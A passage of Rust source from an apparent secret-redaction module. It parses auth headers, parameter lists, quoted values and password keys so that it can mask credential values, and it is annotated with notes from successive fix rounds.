/// The bare keyword `token` is followed by a key only when the value has a digit or an
/// upper-case letter (it is not all lower-case); `token authentication-flow` is prose. An
/// all-upper run counts (an existing chela-context test pins `token QQQQ…` as redacted).
fn token_value_is_key(value: &str) -> bool {
    value
        .chars()
        .any(|c| c.is_ascii_digit() || c.is_ascii_uppercase())
}

/// chela#1317 B71: the name of a credential-bearing auth parameter. A credential list is
/// masked after a scheme word (recognised or not), but a diagnostic list (`approved
/// status=completed`, `ok a=1`) is not, so command text and status words stay visible.
fn is_credential_param_name(name: &str) -> bool {
    let name = name.to_ascii_lowercase();
    const SUFFIXED: [&str; 9] = [
        "password",
        "passwd",
        "pwd",
        "secret",
        "token",
        "api_key",
        "apikey",
        "signature",
        "credential",
    ];
    name == "response"
        || SUFFIXED.iter().any(|n| {
            name == *n
                || name
                    .strip_suffix(n)
                    .is_some_and(|p| matches!(p.as_bytes().last(), Some(b'_' | b'-' | b'.')))
        })
}

/// B71 (chela#1317): whether `s` starts with a `name`, optional blanks, then `=` item.
/// This is the cheap gate for an unrecognised scheme: the speculative list parse runs only
/// for a shape that could be a parameter list, and the parsed result decides whether any
/// item is credential-bearing (fix round 1: not only the first). A first word with no `=`
/// (`approved status=…`) never pays the parse.
fn starts_with_param(s: &str) -> bool {
    let b = s.as_bytes();
    let name = b
        .iter()
        .take_while(|c| c.is_ascii_alphanumeric() || b"!#$%&'*+-.^_`|~".contains(c))
        .count();
    let mut eq = name;
    while matches!(b.get(eq), Some(b' ' | b'\t')) {
        eq += 1;
    }
    name > 0 && b.get(eq) == Some(&b'=')
}

/// B71 fix round 1 (F2): the parse cap, snapped down to a char boundary.
fn cap_len(s: &str) -> usize {
    let mut limit = s.len().min(8 * 1024);
    while !s.is_char_boundary(limit) {
        limit -= 1;
    }
    limit
}

/// B71 fix round 9: whether the bounded parse of `full[..limit]` reached the cap, so the
/// value is not provably complete inside the slice: the list parse ran into the slice end
/// (`cut`), or no list parsed because the first name runs into it.
fn reached_cap(full: &str, limit: usize, p: Option<&ListParse>) -> bool {
    limit < full.len()
        && p.map_or_else(
            || ends_in_partial_name(&full.as_bytes()[..limit], 0),
            |p| p.cut,
        )
}

/// B71 fix round 9: the mask end for a value whose bounded parse reached the cap. It fails
/// closed to the end of the physical line (a real `\r` or `\n`; a JSON-escaped one does not
/// end it), or of the text. The mask runs on past a real line break only where the list
/// parser steps over it to another item (a `,`/`;` before it, or a folded line), so it is
/// never shorter than main's list. No look-ahead shortens it. One forward pass.
fn capped_end(s: &str) -> usize {
    let b = s.as_bytes();
    let mut j = 0;
    loop {
        j += b[j..]
            .iter()
            .position(|c| matches!(c, b'\r' | b'\n'))
            .unwrap_or(b.len() - j);
        if j == b.len() {
            return j;
        }
        let mut k = j;
        loop {
            match b[..k] {
                [.., b' ' | b'\t'] => k -= 1,
                [.., b'\\', b'r' | b'n' | b't'] => k -= 2,
                _ => break,
            }
        }
        let after_sep = matches!(b[..k].last(), Some(b',' | b';'));
        let brk = b[j..]
            .iter()
            .take_while(|c| matches!(c, b'\r' | b'\n'))
            .count();
        // B71 fix round 10 (C2): a blank as [`gap`] reads it (a JSON-escaped `\t` too).
        let folded = blank_run(b, j + brk) > j + brk;
        let next = list_seps(b, j);
        if !(after_sep || folded) || !starts_item(b, next) {
            return j;
        }
        j = next;
    }
}

/// B71 fix round 4: whether a list-item name is really the start of a new auth header
/// (`authorization=…`). Such text ends the current parameter list, so a repeated
/// `authorization=A` line is not re-parsed as one 8 KiB list at every match.
fn is_auth_keyword(name: &str) -> bool {
    const KEYS: [&str; 4] = [
        "authorization",
        "proxy-authorization",
        "x-api-key",
        "private-token",
    ];
    KEYS.iter().any(|k| name.eq_ignore_ascii_case(k))
}

/// B71 fix round 4 (T1): the earliest offset of an `Authorization:`-family keyword, so a
/// credential-free list skip cannot jump over a second header and leave its value visible.
fn next_auth_keyword(s: &str) -> Option<usize> {
    const KEYS: [&str; 4] = [
        "authorization",
        "proxy-authorization",
        "x-api-key",
        "private-token",
    ];
    let b = s.as_bytes();
    let word_byte = |c: u8| c.is_ascii_alphanumeric() || c == b'_';
    (0..b.len()).find(|&i| {
        !b.get(i.wrapping_sub(1)).is_some_and(|c| word_byte(*c))
            && KEYS.iter().any(|k| {
                b[i..]
                    .get(..k.len())
                    .is_some_and(|w| w.eq_ignore_ascii_case(k.as_bytes()))
            })
    })
}

/// B71 fix round 4 (T3): whether a capped slice ends while a parameter name (or the blanks
/// before its `=`) is still being read. The name run or its trailing blanks reach the slice
/// end without a `=`, so the cap cut the next item and the list must fail closed.
fn ends_in_partial_name(b: &[u8], i: usize) -> bool {
    // B71 fix round 5 (U1): a space-delimited item leaves the cursor at the end of the
    // previous value, so look after the gap before deciding the name was cut. B71 fix round
    // 10: the gap is read by [`gap_scan`], the parser's own reading (a JSON-escaped `\t`
    // included), and a gap that runs into the slice end is a cut.
    let (g, open) = gap_scan(b.get(i..).unwrap_or_default());
    if open {
        return true;
    }
    let mut i = i + g;
    // B71 fix round 8 (C1): a cap before the `=` of an item after a line break the gap does
    // not fold is a cut too: main reads on into that item.
    if let Some(eol) = line_break(&b[i..]) {
        i += eol;
        if i >= b.len() {
            return true;
        }
    }
    let name = b.get(i..).map_or(0, |t| {
        t.iter()
            .take_while(|c| c.is_ascii_alphanumeric() || b"!#$%&'*+-.^_`|~".contains(c))
            .count()
    });
    if name == 0 {
        return false;
    }
    let mut j = i + name;
    while matches!(b.get(j), Some(b' ' | b'\t')) {
        j += 1;
    }
    j >= b.len()
}

/// A run of list separators from `j`: `,`, `;`, blanks and real or JSON-escaped breaks.
fn list_seps(b: &[u8], mut j: usize) -> usize {
    loop {
        match (b.get(j), b.get(j + 1)) {
            (Some(b',' | b';' | b' ' | b'\t' | b'\r' | b'\n'), _) => j += 1,
            (Some(b'\\'), Some(b'r' | b'n' | b't')) => j += 2,
            _ => return j,
        }
    }
}

/// Whether a `name=` (or `name*=`) item starts at `i`.
fn starts_item(b: &[u8], i: usize) -> bool {
    let t = b.get(i..).unwrap_or_default();
    let name = if t.first() == Some(&b'\'') {
        0
    } else {
        t.iter()
            .take_while(|c| c.is_ascii_alphanumeric() || b"!#$%&'*+-.^_`|~".contains(c))
            .count()
    };
    name > 0
        && t[name..]
            .iter()
            .find(|c| !matches!(c, b' ' | b'\t'))
            .is_some_and(|c| *c == b'=')
}

/// B71 fix round 2 (F1): the true end of a quoted header value whose content starts at
/// `start` (just after the opening quote). B71 fix round 3: the mask stops only at the
/// unescaped closing quote or a real line break, never at a `;` inside the quotes, matching
/// the capture class the `{0,8192}` bound replaced.
fn quoted_mask_end(b: &[u8], start: usize) -> usize {
    let quote = match start.checked_sub(1).and_then(|i| b.get(i)).copied() {
        Some(q) if q == b'"' || q == b'\'' => q,
        _ => b'"',
    };
    let mut j = start;
    while let Some(&c) = b.get(j) {
        match c {
            b'\r' | b'\n' => return j,
            b'\\' if b.get(j + 1) == Some(&quote) => return j,
            _ if c == quote => return j,
            _ => j += 1,
        }
    }
    b.len()
}

/// chela#1317 B71 item 5: a short bare value is still a secret under one of these keys.
/// Fix round 12: `token`/`secret`/`pwd`/`api_key`/`apikey` keys behave as on main (#1391).
fn is_password_type_key(key: &str) -> bool {
    let key = key.to_ascii_lowercase();
    const NAMES: [&str; 2] = ["password", "passwd"];
    NAMES.iter().any(|n| {
        key == *n
            || key
                .strip_suffix(n)
                .is_some_and(|p| matches!(p.as_bytes().last(), Some(b'_' | b'-' | b'.')))
    })
}

/// Length of an auth-header value at the start of `s` (the rest of the text): an optional
/// scheme word (`Bearer`, `Basic`, …) and whitespace, then one token with no whitespace, or
/// a quoted one. chela#1295: a parameter list after a scheme (`Digest username="u", …`,
/// `AWS4-HMAC-SHA256 Credential=…, Signature=…`, `oauth oauth_signature="…"`) runs through
/// its last parameter, also when it starts on a folded line. Whatever follows is command text.
/// B71 (chela#1317): `aws4-`/`goog4-` join `scram-` as prefixes, `PrivateToken` is a scheme,
/// and an unrecognised scheme word — or a value with no scheme — opens a parameter list when
/// that list carries a credential-bearing name.
fn unquoted_header_len(s: &str) -> (usize, usize) {
    const SCHEMES: [&str; 19] = [
        "aws4-hmac-sha256",
        "custom",
        "signature",
        "bearer",
        "basic",
        "token",
        "digest",
        "bot",
        "apikey",
        "negotiate",
        "ntlm",
        "dpop",
        "ssws",
        "oauth",
        "hoba",
        "mutual",
        "hawk",
        "vapid",
        "privatetoken",
    ];
    // A token ends at whitespace or a shell metacharacter: credential tokens never hold one,
    // and the text after it is command text that must stay visible.
    let end = |s: &str| {
        s.find(|c| is_token_end(c) || "\"'\\".contains(c))
            .unwrap_or(s.len())
    };
    let first = end(s);
    let word = &s[..first];
    let skipped = gap(&s.as_bytes()[first..]);
    let token = &s[first + skipped..];
    let known = SCHEMES.iter().any(|w| word.eq_ignore_ascii_case(w))
        || ["scram-", "aws4-", "goog4-"].iter().any(|p| {
            word.get(..p.len())
                .is_some_and(|w| w.eq_ignore_ascii_case(p))
        });
    // `scanned` is how far a parse proved the text credential-free. It only exceeds the mask
    // when a list parsed with no credential and was not cut, so a repeated same-line header
    // can be skipped instead of re-parsed (fix round 3 keeps this shape linear after the
    // coarse `+1024` margin was removed).
    let mut scanned = first;
    // A recognised scheme always opens a list. An unknown scheme word opens one for any
    // `name=value` shape (`approved status=…` is not one), and the parsed list decides:
    // fix round 1 masks it when ANY item is credential-bearing.
    if skipped > 0 && (known || starts_with_param(token)) {
        let limit = cap_len(token);
        let p = auth_params_len(&token[..limit], !known);
        // F2: a list still open at the cap fails closed. B71 fix round 9: structurally, to the
        // end of the physical line (see [`capped_end`]); no look-ahead shortens it. That also
        // keeps repeated headers linear: the extended mask makes every later match skip
        // before it parses again. Below the cap only the parsed list decides.
        if reached_cap(token, limit, p.as_ref()) {
            let mask = first + skipped + capped_end(token);
            return (mask, mask);
        }
        if let Some(p) = p {
            // B71 fix round 7 (I1): a keyword break masks through the keyword item and every
            // following list item (the parse ran to the list end), so the item's value cannot
            // stay visible; plain trailing text still survives at the list end.
            if p.keyword_break || known || p.credential {
                let mask = first + skipped + p.len.max(end(token));
                return (mask, mask);
            }
            // Proven credential-free over the parsed prefix: skip past it next time.
            scanned = scanned.max(first + skipped + p.len);
        }
    }
    if !known {
        // B71 (chela#1317): a scheme-less value that starts with a credential-bearing list
        // (`username="qa", response="…"`, `Credential=…, Signature=…`) masks the whole list.
        let limit = cap_len(s);
        let p = auth_params_len(&s[..limit], true);
        // F2 (fix round 2): a scan that stops at the cap fails closed, as on the scheme path.
        if reached_cap(s, limit, p.as_ref()) {
            let mask = capped_end(s);
            return (mask, mask);
        }
        if let Some(p) = p {
            if p.keyword_break || p.credential {
                let mask = p.len.max(first);
                return (mask, mask);
            }
            scanned = scanned.max(first.max(p.len));
        }
        return (first, scanned.max(first));
    }
    // A quoted credential (`Bot "…"`, JSON `Bearer \"…\"`) runs to its closing quote.
    match quoted_end(token.as_bytes(), 0).unwrap_or_else(|| end(token)) {
        0 => (first, first),
        n => {
            let mask = first + skipped + n;
            (mask, mask)
        }
    }
}

/// The blanks at the start of `b`, with at most one folded line (a line break that a blank
/// follows). A JSON-escaped tab or line break (`\t`, `\r\n`, `\n` as text) counts too.
fn gap(b: &[u8]) -> usize {
    gap_scan(b).0
}

/// B71 fix round 10: the one reading of a gap, shared by [`gap`] (the list parser) and every
/// cap check, so they cannot drift apart again. Returns the gap length and whether the scan
/// ran into the end of `b`: a blank run, a partial blank (a lone trailing `\`), a partial or
/// complete line break, or the blanks after it reach the end. More bytes past the end of a
/// capped slice could then lengthen the gap and join the next item, so that is a cap cut.
fn gap_scan(b: &[u8]) -> (usize, bool) {
    let j = blank_run(b, 0);
    if j >= b.len() || b[j..] == *b"\\" {
        return (j, true);
    }
    let Some(eol) = line_break(&b[j..]) else {
        return (j, false);
    };
    let lf = j + eol;
    let k = blank_run(b, lf);
    let open = k >= b.len() || b[k..] == *b"\\";
    (if k > lf && lf <= b.len() { k } else { j }, open)
}

/// The blanks from `j` in a gap: a space, a tab or a JSON-escaped tab (`\t` as text).
fn blank_run(b: &[u8], mut j: usize) -> usize {
    loop {
        match (b.get(j), b.get(j + 1)) {
            (Some(b' ' | b'\t'), _) => j += 1,
            (Some(b'\\'), Some(b't')) => j += 2,
            _ => return j,
        }
    }
}

/// The length of the real or JSON-escaped line break at the start of `t`, as a gap folds
/// it. A break cut short by the end of `t` (`\r`, `\`, `\r\`) counts at its full length,
/// which runs past the end: the caller reads that as a gap open at the end.
fn line_break(t: &[u8]) -> Option<usize> {
    [&b"\r\n"[..], b"\n", br"\r\n", br"\n"]
        .iter()
        .find(|eol| t.starts_with(eol) || (!t.is_empty() && eol.starts_with(t)))
        .map(|eol| eol.len())
}

/// chela#1295: the end of a quoted string that starts at `i`, or `None` when no quote
/// starts there. The opening quote may follow `d` backslashes (JSON inside JSON: `\"`,
/// `\\\"`); a quote closes the string when the `r` backslashes before it encode a plain
/// quote at that depth (`r >= d` and `(r - d) % (2d + 2) == 0`), so `\\\"` inside a `\"…\"`
/// string is a quoted pair. An unterminated string runs to the end of the line.
fn quoted_end(b: &[u8], i: usize) -> Option<usize> {
    let depth = b.get(i..)?.iter().take_while(|c| **c == b'\\').count();
    let quote = *b.get(i + depth).filter(|c| matches!(c, b'"' | b'\''))?;
    let (mut j, mut run) = (i + depth + 1, 0);
    while let Some(&c) = b.get(j) {
        #[cfg(test)]
        value_read(1);
        match c {
            b'\r' | b'\n' => return Some(j),
            b'\\' => run += 1,
            _ if c == quote && run >= depth && (run - depth) % (2 * depth + 2) == 0 => {
                return Some(j + 1);
            }
            _ => run = 0,
        }
        j += 1;
    }
    Some(b.len())
}

/// Whether the quoted string that opens at `i` and that [`quoted_end`] ends at `end` stopped at
/// a closing quote of the same depth (the backslash run before it encodes a plain quote), not
/// at a line or text end whose last byte happens to be a quote (`token=\"é"`: chela#44 round 3).
fn quoted_closed(b: &[u8], i: usize, end: usize) -> bool {
    let depth = b[i..].iter().take_while(|c| **c == b'\\').count();
    let open = i + depth + 1;
    let run = b[open..end.saturating_sub(1).max(open)]
        .iter()
        .rev()
        .take_while(|c| **c == b'\\')
        .count();
    end > open && b[end - 1] == b[open - 1] && run >= depth && (run - depth) % (2 * depth + 2) == 0
}

/// chela#440: the quote at `i` (after the key at `k` and its `:`) closes a call's string
/// argument the key sits in, not a value: `input('Password: ')`. The shape is exact: a plain
/// quote, then `)`, and the same quote opens the string right after a `(` earlier on the key's
/// line (at most 128 bytes back, no line break or quote of that kind between). A later quote on
/// the line does not change it: it opens a string of its own (`getpass("Token: ") or
/// secret: "v"`). Any other quote (a cut `"password": ")Zq7`) opens a value.
fn closes_call_string(b: &[u8], k: usize, i: usize) -> bool {
    let Some(&q) = b.get(i) else {
        return false;
    };
    if !matches!(q, b'"' | b'\'') || b.get(i + 1) != Some(&b')') {
        return false;
    }
    let from = k.saturating_sub(128);
    let open = b[from..k]
        .iter()
        .rposition(|c| *c == q || matches!(c, b'\r' | b'\n'))
        .map(|p| from + p);
    open.is_some_and(|p| b[p] == q && p > 0 && b[p - 1] == b'(')
}

/// The length of the backslash run at `j` when it stays inside a bare value, or `None`
/// when it ends the value: a run before a quote, or a JSON-escaped line break or tab. The
/// caller steps over the whole run, so a long run costs one scan.
fn escape_run(b: &[u8], j: usize) -> Option<usize> {
    let n = b[j..].iter().take_while(|c| **c == b'\\').count();
    let ends = n == 1 && matches!(b.get(j + 1), Some(b'r' | b'n' | b't'))
        || matches!(b.get(j + n), Some(b'"' | b'\''));
    (!ends).then_some(n)
}

/// chela#1295: length of an auth-param list at the start of `s`. Items are `name=value`
/// (`name*=` for an RFC 8187 extended value), blanks allowed around `=`. A value is a quoted
/// string (see [`quoted_end`]), or a run up to whitespace, a comma or a quote. A shell
/// metacharacter ends the run, and so does `;` unless another `, name=` follows before the
/// next blank with no other metacharacter between (`SignedHeaders=host;range, …`), so command
/// text after the list stays visible. Items are joined by runs of `,` and `;` (a folded line
/// may follow), or by blanks when another `name=` comes next. `None` when `s` does not start
/// with an item. Also reports whether any item name is credential-bearing (see
/// [`is_credential_param_name`]), which lets an unrecognised or absent scheme open a list,
/// and whether the parse stopped at the slice end before the value had really ended (a cap
/// cut), so the caller can fail closed (fix round 2).
struct ListParse {
    len: usize,
    credential: bool,
    cut: bool,
    /// A header-like `name=` item (`x-api-key=…`) appeared before any credential, on the
    /// scheme-less or unknown-scheme path. The caller masks through the whole list, so the
    /// item's value cannot stay visible (fix round 7, I1; the mask no longer stops at the
    /// item, which left its value exposed).
    keyword_break: bool,
}

fn auth_params_len(s: &str, break_on_keyword: bool) -> Option<ListParse> {
    let b = s.as_bytes();
    let blanks = |j: usize| {
        j + b.get(j..).map_or(0, |t| {
            t.iter().take_while(|c| matches!(c, b' ' | b'\t')).count()
        })
    };
    // The `=` of the `name=` (or `name*=`) that starts at `i`, if one does.
    let name_eq = |i: usize| {
        // A `'` only inside a name (`x'hint`): as its first byte it is a quote.
        let name = b
            .get(i..)
            .filter(|t| t.first() != Some(&b'\''))
            .map_or(0, |t| {
                t.iter()
                    .take_while(|c| c.is_ascii_alphanumeric() || b"!#$%&'*+-.^_`|~".contains(c))
                    .count()
            });
        let eq = blanks(i + name);
        let extended = name > 0 && b[i + name - 1] == b'*';
        (name > 0 && b.get(eq) == Some(&b'=')).then_some((name, eq, extended, eq > i + name))
    };
    let seps = |j: usize| list_seps(b, j);
    // B71 fix round 9: a look-ahead that ran into the slice end decided without the bytes
    // after it, so the parse is not provably complete (a cap cut).
    let hit_end = std::cell::Cell::new(false);
    // From a `;` at `j`: the next whitespace or comma, and the next metacharacter before it.
    // Cached, so a run of `;` (`a=;a=;…`) looks ahead once rather than once per `;`. A cached
    // `(from, k, meta)` holds for any `j` in `[from, k]`: `k` is the first whitespace or comma
    // at or after `from`, `meta` the first metacharacter at or after `from` (or `k`).
    let ahead = std::cell::Cell::new(None::<(usize, usize, usize)>);
    let look = |j: usize| {
        let meta_from = |from: usize, k: usize| {
            from + b[from..k]
                .iter()
                .take_while(|c| !b"|&<>()$`{}".contains(c))
                .count()
        };
        let (k, meta) = match ahead.get() {
            Some((from, k, meta)) if from <= j && j <= k => {
                (k, if meta >= j { meta } else { meta_from(j, k) })
            }
            _ => {
                let k = j + b[j..]
                    .iter()
                    .take_while(|c| !c.is_ascii_whitespace() && **c != b',')
                    .count();
                (k, meta_from(j, k))
            }
        };
        ahead.set(Some((j, k, meta)));
        (k, meta)
    };
    // The end of the unquoted value that starts at `j`.
    let run = |mut j: usize, extended: bool| {
        while let Some(&c) = b.get(j) {
            if c == b'\\' {
                match escape_run(b, j) {
                    Some(n) => j += n,
                    None => break,
                }
                continue;
            }
            let quote = matches!(c, b'"' | b'\'') && !(extended && c == b'\'');
            if c.is_ascii_whitespace() || c == b',' || quote {
                break;
            }
            if b";|&<>()$`".contains(&c) {
                if c == b';' {
                    let (k, meta) = look(j);
                    if meta == k && b.get(k) == Some(&b',') && name_eq(seps(k)).is_some() {
                        return k;
                    }
                    // A cap at, or in the name after, the `, ` the look-ahead needs.
                    if meta == k && b.get(k).is_none_or(|c| *c == b',') {
                        let next = seps(k);
                        if next >= b.len() || ends_in_partial_name(b, next) {
                            hit_end.set(true);
                        }
                    }
                }
                break;
            }
            j += 1;
        }
        j
    };
    let (mut i, mut len) = (0, None);
    let mut credential = false;
    let mut cut = false;
    let mut keyword_break = false;
    while let Some((name, eq, extended, spaced)) = name_eq(i) {
        // B71 fix round 6 (V1): only before any credential has been seen. A list
        // that already carries a credential is a real credential list and is parsed
        // through (so it masks fully, as main).
        // B71 fix round 7 (I1): record the break but keep parsing to the list end, so the
        // caller masks this keyword item and its value (and any items after it) instead of
        // ending the mask at the item and leaving its value visible.
        if break_on_keyword && !credential && len.is_some() && is_auth_keyword(&s[i..i + name]) {
            keyword_break = true;
        }
        if is_credential_param_name(&s[i..i + name]) {
            credential = true;
        }
        let mut value = blanks(eq + 1);
        // `YII= realm=…`, `Basic abc= failed`: after blanks, an unquoted value counts only in
        // a list (a later item, `name = v`, or a `,`/`;` after it), and never a `name=`.
        if value > eq + 1 && quoted_end(b, value).is_none() {
            let after = blanks(run(value, extended));
            if after >= b.len() {
                hit_end.set(true);
            }
            let list = len.is_some() || spaced || matches!(b.get(after), Some(b',' | b';'));
            if !list || name_eq(value).is_some() {
                value = eq + 1;
            }
        }
        i = match quoted_end(b, value) {
            // A stray quote (`a="b="c"`) closes early: the value runs on to a separator.
            Some(close) if b.get(close).is_some_and(u8::is_ascii_alphanumeric) => {
                close
                    + b[close..]
                        .iter()
                        .take_while(|c| !c.is_ascii_whitespace() && !b",;".contains(c))
                        .count()
            }
            Some(close) => close,
            None => run(value, extended),
        };
        len = Some(i);
        let sep = blanks(i);
        if sep >= b.len() {
            // The item's trailing blanks reach the slice end: only a cap cuts a list here.
            cut = true;
            break;
        }
        i = match b.get(sep) {
            Some(b',' | b';') => {
                let next = seps(sep);
                if next >= b.len() {
                    cut = true;
                }
                next
            }
            _ if gap(&b[i..]) > 0 && name_eq(i + gap(&b[i..])).is_some() => i + gap(&b[i..]),
            _ => break,
        };
    }
    // B71 fix round 4 (T3): the loop can stop because the next item's name starts inside
    // the slice but its `=` is beyond it. That is a cap cut, so fail closed.
    if !cut && len.is_some() && (hit_end.get() || ends_in_partial_name(b, i)) {
        cut = true;
    }
    len.map(|n| ListParse {
        len: n,
        credential,
        cut,
        keyword_break,
    })
}

/// Whether an already-masked value starts at `at` (main's rule, [`Rules::Main`]).
fn is_marker_at(text: &str, at: usize) -> bool {
    text[at..].starts_with("[REDACTED:")
}

/// chela#54: the longest label a marker is read with here; a longer one is plain text.
const MARKER_LABEL_MAX: usize = 256;

/// chela#54: the length of the run of whole `[REDACTED:<label>]` markers at `at`, 0 when none
/// starts there. A marker exempts exactly its own bytes: a caller compares this run with the
/// value it would mask, so marker-shaped text with anything glued to it is a value like any
/// other and is masked whole, whoever wrote the marker.
fn marker_run(text: &str, at: usize) -> usize {
    let mut end = at;
    while text[end..].starts_with("[REDACTED:") {
        let body = end + "[REDACTED:".len();
        let hay = &text.as_bytes()[body..text.len().min(body + MARKER_LABEL_MAX)];
        match hay.iter().position(|c| *c == b']') {
            Some(n) if is_marker_label(&text[body..body + n]) => end = body + n + 1,
            _ => break,
        }
    }
    end - at
}

/// chela#1295: the end of a bare auth-parameter value starting at `i`. It runs to whitespace,
/// `;`, `&`, a quote, a shell metacharacter or brace, or an escape (see [`escape_run`]); a
/// `,` ends it only before whitespace, the end, or another `name=` (`password=ab,cd` is one
/// value).
fn bare_param_end(b: &[u8], i: usize) -> usize {
    let mut j = i;
    while let Some(&c) = b.get(j) {
        #[cfg(test)]
        value_read(1);
        let list_end = c == b',' && {
            let name = b[j + 1..]
                .iter()
                .take_while(|c| c.is_ascii_alphanumeric() || b"-_.".contains(c))
                .count();
            let eq = b[j + 1 + name..]
                .iter()
                .position(|c| !matches!(c, b' ' | b'\t'));
            b.get(j + 1).is_none_or(u8::is_ascii_whitespace)
                || name > 0 && eq.is_some_and(|k| b[j + 1 + name + k] == b'=')
        };
        if c == b'\\' {
            match escape_run(b, j) {
                Some(n) => j += n,
                None => break,
            }
            continue;
        }
        if c.is_ascii_whitespace() || b";&\"'|<>()$`{}".contains(&c) || list_end {
            break;
        }
        j += 1;
    }
    j
}

/// `PWD`, exact case, assigned with `=` as a shell variable (at the text start or after
/// a blank or a JSON-escaped break: `PWD=/x`, `declare -x PWD="/home/u"`), whose value at `at`
/// is a path ([`is_path_value`]): the shell's working directory. (`OLDPWD` never reaches here:
/// rule A reads `pwd` only alone or after a separator.) Any other spelling or place
/// (`Uid=sa;PWD=x`, ODBC `Pwd=`, JSON `"pwd":`) is a password (round 3b; chela#440 round 2).
fn is_working_dir(text: &str, key: Range<usize>, at: usize) -> bool {
    let b = text.as_bytes();
    let k = key.start;
    let shell = k == 0
        || b[k - 1].is_ascii_whitespace()
        || k >= 2 && b[k - 2] == b'\\' && matches!(b[k - 1], b'n' | b'r' | b't');
    let start = at + usize::from(matches!(b.get(at), Some(b'"' | b'\'')));
    shell && &text[key] == "PWD" && is_path_value(&b[start..start + path_run(&b[start..])])
}

/// The length of the run a shell would read as one word at the start of `b`: up to a blank, a
/// quote or a shell metacharacter (`$`, `{`, `}` and `\` stay in it).
fn path_run(b: &[u8]) -> usize {
    b.iter()
        .take_while(|c| !c.is_ascii_whitespace() && !b";&\"'|<>()`".contains(c))
        .count()
}

/// The whole value `v` is a path: absolute (`/`), home (`~`, `$HOME`, `${HOME}`, then the end
/// or `/`), relative (`.`/`..`, then the end, `/` or `\`) or a Windows drive (`C:\`, `C:/`), then
/// only letters, digits and `._-~/\`. A `=`, `+` or any other byte (a base64 secret such as
/// `/xK9…==`) is not a path.
fn is_path_value(v: &[u8]) -> bool {
    let sep = |p: usize| v.get(p).is_none_or(|c| matches!(c, b'/' | b'\\'));
    let head = if v.starts_with(b"/") {
        1
    } else if v.starts_with(b"${HOME}") && sep(7) {
        7
    } else if v.starts_with(b"$HOME") && sep(5) {
        5
    } else if v.starts_with(b"~") && sep(1) {
        1
    } else if v.starts_with(b"..") && sep(2) {
        2
    } else if v.starts_with(b".") && sep(1) {
        1
    } else if v.len() >= 3 && v[0].is_ascii_alphabetic() && v[1] == b':' && sep(2) {
        3
    } else {
        return false;
    };
    v[head..]
        .iter()
        .all(|c| c.is_ascii_alphanumeric() || b"._-~/\\".contains(c))
}

/// chela#44 rule A: the value a credential key `key` owns at `i` (after `=`, or after `:`
/// when `colon`), at any length: the end of the scan and the range to mask, `None` for an
/// exception. A quoted value masks its content, quotes excluded, so an existing quoted-value
/// mask keeps its label. A bare value (`=` only: an unquoted `name: v` is YAML prose, a
/// documented exception, except a `passphrase:` and any key after a call's string argument on
/// its line in [`rule_a_extra_spans`], [`after_call_string`]) is [`bare_param_end`]'s run, extended over a `$` and the group it
/// opens (`$(..)`, `${..}`), a backtick or a `(..)` group, and a quoted string after an inner
/// `=` (`token=password='x'`) or glued between value bytes (`ab"cd"ef`, `""x`; a quote
/// before `,` `:` `}` `]` or a blank closes a JSON string the value sits in).
///
/// Round 3: every exception is exact, the WHOLE value one non-secret form, else it is masked:
/// empty or `==`; whole markers; printf placeholders only; a mask shape (`*****`); one shell
/// reference ([`is_reference`]); for a key that is not password-type (`pass`, `pwd`,
/// `secret`), a call or subscript ([`is_call`]), `true`/`false`/`null` or digits only.
fn rule_a_value(
    text: &str,
    i: usize,
    (key, key_at): (&str, usize),
    colon: bool,
    extra: bool,
) -> (usize, Option<Range<usize>>) {
    let b = text.as_bytes();
    if !colon && b.get(i) == Some(&b'$') && matches!(b.get(i + 1), Some(b'\'' | b'"')) {
        return rule_a_value(text, i + 1, (key, key_at), colon, extra);
    }
    // Whether a value byte follows at `p` (not a blank or JSON structure).
    let glued = |p: usize| match b.get(p) {
        Some(b',' | b':' | b'}' | b']') | None => false,
        Some(b'"' | b'\'' | b'$') => true,
        Some(_) => bare_param_end(b, p) > p,
    };
    let mut j = i;
    if let Some(end) = quoted_end(b, i) {
        let depth = b[i..].iter().take_while(|c| **c == b'\\').count();
        let open = i + depth + 1;
        let closed = quoted_closed(b, i, end);
        if colon && closes_call_string(b, key_at, i) {
            return (i, None);
        }
        if colon || !closed || !glued(end) {
            let close = if closed { end - 1 - depth } else { end };
            let mask = close > open && marker_run(text, open) != close - open;
            return (end, mask.then_some(open..close));
        }
        j = end;
    } else if colon && (is_passphrase_key(key) || extra && after_call_string(b, key_at)) {
        // r554 round 2: a bare YAML `passphrase:` value (`a passphrase: v w`) is a secret to its
        // plain scalar's end; `passphrase` is not a prose word the way `token` is. chela#541:
        // so is any credential key's bare value after a call's string argument on its line
        // (`input('Password: ') secret: v`), where main's old mask ran to the line end.
        let end = yaml_value_scan(b, i).0;
        let v = &b[i..end];
        let null = v == b"~" || v.eq_ignore_ascii_case(b"null");
        let mask = end > i && !null && marker_run(text, i) != end - i;
        return (end, mask.then_some(i..end));
    } else if colon || b.get(i) == Some(&b'=') {
        return (i, None);
    }
    loop {
        j = bare_param_end(b, j);
        match b.get(j) {
            Some(b'$') if matches!(b.get(j + 1), Some(b'(' | b'{')) => j = group_end(b, j + 1),
            Some(b'$') => j += 1,
            Some(b'(' | b'`') => j = group_end(b, j),
            Some(b'"' | b'\'' | b'\\') if j > i => {
                let quote = j + b[j..].iter().take_while(|c| **c == b'\\').count();
                if b[j - 1] != b'=' && !glued(quote + 1) {
                    break;
                }
                match quoted_end(b, j) {
                    Some(end) => j = end,
                    None => break,
                }
            }
            _ => break,
        }
    }
    let v = &b[i..j];
    let k = key.to_ascii_lowercase();
    let password = ["pass", "pwd", "secret"].iter().any(|w| k.contains(w));
    // A rule-A match inside an exempt value would need a `=` or `:` in it: none, so the caller
    // may skip the value whole (linear) without hiding a later key from this rule.
    let plain = !v.contains(&b'=') && !v.contains(&b':');
    let exempt = j == i
        || marker_run(text, i) == j - i
        || plain
            && (only_placeholders(v)
                || !password && is_named_placeholder(v)
                || v.len() >= 3 && v.iter().all(|c| b"*.xX".contains(c))
                // Round 3b: under a password-type key only `$NAME`/`${NAME}`, not `$(..)`.
                || is_reference(v) && (!password || v[0] == b'$' && v.get(1) != Some(&b'('))
                || !password
                    && (is_call(v, 0) == Some(v.len())
                        || [&b"true"[..], b"false", b"null", b"none", b"nil", b"undefined"]
                            .iter()
                            .any(|w| v.eq_ignore_ascii_case(w))
                        || v.iter().all(u8::is_ascii_digit)));
    (j, (!exempt).then_some(i..j))
}

/// chela#541: a call's string argument closes earlier on the line of the key at `k` (a quote
/// then `)`, the same quote opened right after a `(`; at most 256 bytes back): the shape whose
/// key [`closes_call_string`] exempts. One pass over the window.
fn after_call_string(b: &[u8], k: usize) -> bool {
